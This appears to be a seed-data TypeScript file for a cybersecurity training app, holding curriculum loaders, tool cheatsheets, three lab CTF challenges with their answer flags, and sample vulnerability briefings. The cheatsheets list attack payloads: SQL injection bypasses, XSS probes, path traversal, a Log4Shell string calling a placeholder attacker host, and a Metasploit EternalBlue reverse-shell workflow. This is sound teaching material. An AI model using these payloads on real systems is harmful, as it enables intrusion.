import type {
  Briefing,
  Cheatsheet,
  CtfChallenge,
  RoadmapEdge,
  RoadmapNode,
  RoadmapPhase,
} from "./types";
import { uid } from "./utils";

type Cmd = [command: string, description: string];

/* -------------------------------------------------------------------------- */
/* Builders                                                                    */
/* -------------------------------------------------------------------------- */

/* The curriculum is generated from the official roadmap.sh/cyber-security
 * graph and its per-topic markdown notes. See scripts/generate-curriculum.py. */
import officialCurriculum from "@/data/cyber-security-official.json";

export function buildSeedPhases(): RoadmapPhase[] {
  return officialCurriculum.phases as RoadmapPhase[];
}

export function buildSeedNodes(): RoadmapNode[] {
  const now = new Date().toISOString();
  return (officialCurriculum.nodes as RoadmapNode[]).map((node) => ({
    ...node,
    createdAt: node.createdAt ?? now,
    updatedAt: node.updatedAt ?? now,
  }));
}

export function buildSeedEdges(): RoadmapEdge[] {
  return officialCurriculum.edges as RoadmapEdge[];
}

export function buildSeedCheatsheets(): Cheatsheet[] {
  const data: Array<{
    title: string;
    slug: string;
    category: string;
    icon: string;
    description: string;
    commands: Cmd[];
  }> = [
    {
      title: "Nmap",
      slug: "nmap",
      category: "Reconnaissance",
      icon: "ScanSearch",
      description: "Network discovery and security auditing.",
      commands: [
        ["nmap -sS target", "Stealth SYN scan"],
        ["nmap -sV -sC target", "Version detection + default scripts"],
        ["nmap -A target", "Aggressive scan (OS, versions, scripts, traceroute)"],
        ["nmap -p- target", "Scan all 65,535 TCP ports"],
        ["nmap --script vuln target", "Run vulnerability scripts"],
        ["nmap -Pn target", "Skip host discovery (treat host as up)"],
        ["nmap -O target", "OS detection"],
      ],
    },
    {
      title: "Linux Privilege Escalation",
      slug: "linux-privesc",
      category: "Post Exploitation",
      icon: "ArrowUpRight",
      description: "Enumeration and common Linux escalation paths.",
      commands: [
        ["id && whoami && hostname", "Basic identity enumeration"],
        ["uname -a", "Kernel version (look for known exploits)"],
        ["sudo -l", "List allowed sudo commands"],
        ["find / -perm -u=s -type f 2>/dev/null", "Find SUID binaries"],
        ["find / -writable -type d 2>/dev/null", "Find writable directories"],
        ["cat /etc/passwd", "List local users"],
        ["crontab -l && ls -la /etc/cron*", "Inspect scheduled tasks"],
        ["ps aux", "List processes (look for running as root)"],
        ["linpeas.sh", "Run LinPEAS enumeration script"],
      ],
    },
    {
      title: "Burp Suite / Web Payloads",
      slug: "burp-web",
      category: "Web App Security",
      icon: "Globe",
      description: "Common payloads and filters for web testing.",
      commands: [
        ["' OR '1'='1", "Basic SQL injection authentication bypass"],
        ["' UNION SELECT 1,2,3-- -", "Union-based SQLi column probe"],
        ["<script>alert(1)</script>", "Basic reflected XSS probe"],
        ["<img src=x onerror=alert(1)>", "Event-handler XSS probe"],
        ["../../etc/passwd", "Path traversal probe"],
        ["{{7*7}}", "Server-side template injection probe"],
        ["${jndi:ldap://attacker/x}", "Log4Shell probe (authorized labs only)"],
      ],
    },
    {
      title: "Wireshark Filters",
      slug: "wireshark",
      category: "Network Defense",
      icon: "Radio",
      description: "Display filters for packet analysis.",
      commands: [
        ["http.request", "Show HTTP requests"],
        ["dns", "Show DNS traffic"],
        ["tcp.flags.syn == 1 && tcp.flags.ack == 0", "Show SYN packets (scan detection)"],
        ["ip.addr == 10.0.0.5", "Traffic to/from a host"],
        ["tcp.port == 443", "TLS/HTTPS traffic"],
        ["frame contains 'password'", "Search packet contents"],
        ["icmp", "Show ICMP traffic"],
      ],
    },
    {
      title: "Metasploit",
      slug: "metasploit",
      category: "Exploitation",
      icon: "Terminal",
      description: "Common msfconsole workflow commands.",
      commands: [
        ["msfconsole", "Launch Metasploit"],
        ["search type:exploit platform:windows smb", "Search exploit modules"],
        ["use exploit/windows/smb/ms17_010_eternalblue", "Select a module"],
        ["set RHOSTS 10.0.0.5", "Set target hosts"],
        ["set PAYLOAD windows/x64/meterpreter/reverse_tcp", "Set payload"],
        ["set LHOST 10.0.0.10", "Set listener address"],
        ["exploit", "Run the exploit"],
        ["sessions -l", "List active sessions"],
      ],
    },
    {
      title: "PowerShell",
      slug: "powershell",
      category: "Windows",
      icon: "PowerShell",
      description: "Useful PowerShell commands for administration and defense.",
      commands: [
        ["Get-Process", "List processes"],
        ["Get-NetTCPConnection -State Listen", "Show listening ports"],
        ["Get-EventLog -LogName Security -Newest 20", "Read recent security events"],
        ["Get-ADUser -Filter *", "Query Active Directory users"],
        ["whoami /priv", "Show current privileges"],
        ["Test-NetConnection host -Port 443", "Test port connectivity"],
      ],
    },
  ];

  return data.map((d, i) => ({
    id: `cheat-${d.slug}`,
    title: d.title,
    slug: d.slug,
    category: d.category,
    icon: d.icon,
    description: d.description,
    order: i,
    commands: d.commands.map(([command, description], j) => ({
      id: `cmd-${d.slug}-${j}`,
      command,
      description,
    })),
    createdAt: new Date().toISOString(),
  }));
}

export function buildSeedChallenges(): CtfChallenge[] {
  const now = new Date().toISOString();
  return [
    {
      id: "ctf-dns-recon",
      title: "DNS Detective",
      difficulty: "Beginner",
      domain: "Forensics",
      linkedTopicId: "dns",
      scenario:
        "A fictional company left a hidden subdomain in its DNS zone. Use passive DNS reconnaissance to find the secret hostname and read the flag stored in its TXT record.",
      tasks: [
        { id: uid("task"), text: "Enumerate subdomains of example-lab.net using public sources." },
        { id: uid("task"), text: "Identify the subdomain named 'secret'." },
        { id: uid("task"), text: "Query its TXT record to retrieve the flag." },
      ],
      hints: [
        "Certificate transparency logs often reveal forgotten subdomains.",
        "Try: dig TXT secret.example-lab.net +short",
      ],
      points: 50,
      published: true,
      order: 0,
      createdAt: now,
    },
    {
      id: "ctf-sql-injection",
      title: "The Leaky Login",
      difficulty: "Intermediate",
      domain: "Web",
      linkedTopicId: "owasp-top-10",
      scenario:
        "A lab web app has a login form vulnerable to SQL injection. Bypass the authentication and retrieve the flag from the admin-only dashboard.",
      tasks: [
        { id: uid("task"), text: "Intercept the login request with a proxy." },
        { id: uid("task"), text: "Inject a payload to make the WHERE clause always true." },
        { id: uid("task"), text: "Log in as admin and read the flag from the dashboard." },
      ],
      hints: [
        "The username field is the vulnerable parameter.",
        "Classic payload: ' OR '1'='1' -- ",
      ],
      points: 100,
      published: true,
      order: 1,
      createdAt: now,
    },
    {
      id: "ctf-linux-privesc",
      title: "SUID Treasure Hunt",
      difficulty: "Advanced",
      domain: "Reverse Engineering",
      linkedTopicId: "privilege-escalation",
      scenario:
        "You have a low-privilege shell on a Linux lab box. Find the misconfigured SUID binary and escalate to root to read /root/flag.txt.",
      tasks: [
        { id: uid("task"), text: "Enumerate SUID binaries with find." },
        { id: uid("task"), text: "Identify the unusual custom binary." },
        { id: uid("task"), text: "Abuse it to spawn a root shell and read the flag." },
      ],
      hints: [
        "Check GTFOBins for known SUID abuse techniques.",
        "Look for binaries outside standard system paths.",
      ],
      points: 150,
      published: true,
      order: 2,
      createdAt: now,
    },
  ];
}

export function buildSeedFlags(): Record<string, string> {
  return {
    "ctf-dns-recon": "flag{dns_r3c0n_m4st3r}",
    "ctf-sql-injection": "flag{sql1_byp4ss_2026}",
    "ctf-linux-privesc": "flag{r00t_th3_b0x}",
  };
}

export function buildSeedBriefings(): Briefing[] {
  return [
    {
      id: "brief-1",
      title: "Critical RCE in widely deployed VPN gateway",
      summary:
        "A heap overflow in a popular VPN appliance allows unauthenticated remote code execution. Patch immediately and check for webshell indicators.",
      severity: "Critical",
      cve: "CVE-2026-0001",
      url: "https://nvd.nist.gov/",
      linkedTopicId: "vpn-proxies",
      date: new Date().toISOString(),
    },
    {
      id: "brief-2",
      title: "Kubernetes RBAC misconfiguration leads to cluster takeover",
      summary:
        "Researchers found default service accounts with overly permissive RBAC in multiple Helm charts. Audit RoleBindings and restrict wildcard verbs.",
      severity: "High",
      cve: "CVE-2026-0142",
      url: "https://kubernetes.io/docs/concepts/security/rbac-good-practices/",
      linkedTopicId: "containers-k8s",
      date: new Date(Date.now() - 86400000).toISOString(),
    },
  ];
}
